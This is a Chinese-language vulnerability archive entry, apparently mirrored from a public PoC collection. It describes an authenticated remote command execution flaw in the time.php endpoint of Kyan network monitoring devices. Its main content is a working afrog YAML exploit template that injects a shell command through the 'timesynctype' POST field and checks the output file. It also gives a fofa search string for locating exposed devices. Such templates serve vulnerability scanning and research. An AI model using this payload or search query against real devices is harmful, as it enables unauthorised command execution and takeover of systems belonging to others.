---
title: 'kyan-network-time-php-rce: Kyan 网络监控设备 time.php 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Kyan网络监控设备
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kyan-network-time-php-rce.yaml
biupoc_url: https://poc.biu.life/ti/raP7scRf5TwrpUzcfVgs1EaJDmSAMGXg_dIGQNc58xmkHYp3FFeLshl47JShfRR3CSp0mY3mc--LWTRypBjLkrluwOmgv9MzK4P5Igpu6cKuU83W2q0ocJp3rJIyY7jmiOb7O3GHFc4WqdVE
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Kyan-%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87-time.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/D-Haiming/gobypoc/blob/main/Kyan-Network-monitoring-time-RCE.json
- https://www.ddosi.org/afrog/
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Kyan-%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87-run.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
---

# kyan-network-time-php-rce: Kyan 网络监控设备 time.php 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/raP7scRf5TwrpUzcfVgs1EaJDmSAMGXg_dIGQNc58xmkHYp3FFeLshl47JShfRR3CSp0mY3mc--LWTRypBjLkrluwOmgv9MzK4P5Igpu6cKuU83W2q0ocJp3rJIyY7jmiOb7O3GHFc4WqdVE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Kyan网络监控设备
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Kyan 网络监控设备 time.php 可在身份验证的情况下执行任意命令, 配合账号密码泄露漏洞，可以获取服务器权限，存在远程命令执行漏洞fofa: title="platform - Login"

## PoC

```yaml
id: kyan-network-time-php-rce

info:
  name: Kyan 网络监控设备 time.php 远程命令执行漏洞
  author: zan8in
  severity: critical
  verified: false
  description: |-
    Kyan 网络监控设备 time.php 可在身份验证的情况下执行任意命令, 配合账号密码泄露漏洞，可以获取服务器权限，存在远程命令执行漏洞
    fofa: title="platform - Login"
  tags: kyan,rce
  created: 2023/09/03

set:
  randstr: randomLowercase(12)
rules:
  r0:
    request:
      method: POST
      path: /time.php
      body: |
        timesynctype=;id>{{randstr}}.txt
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /{{randstr}}.txt
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_kyan-network-time-php-rce-kyan-网络监控设备-time-php-远程命令执行漏洞.yaml`](../../pocs/2025/2025_kyan-network-time-php-rce-kyan-网络监控设备-time-php-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kyan-network-time-php-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Kyan-%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87-time.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/D-Haiming/gobypoc/blob/main/Kyan-Network-monitoring-time-RCE.json
- https://www.ddosi.org/afrog/
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Kyan-%E7%BD%91%E7%BB%9C%E7%9B%91%E6%8E%A7%E8%AE%BE%E5%A4%87-run.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
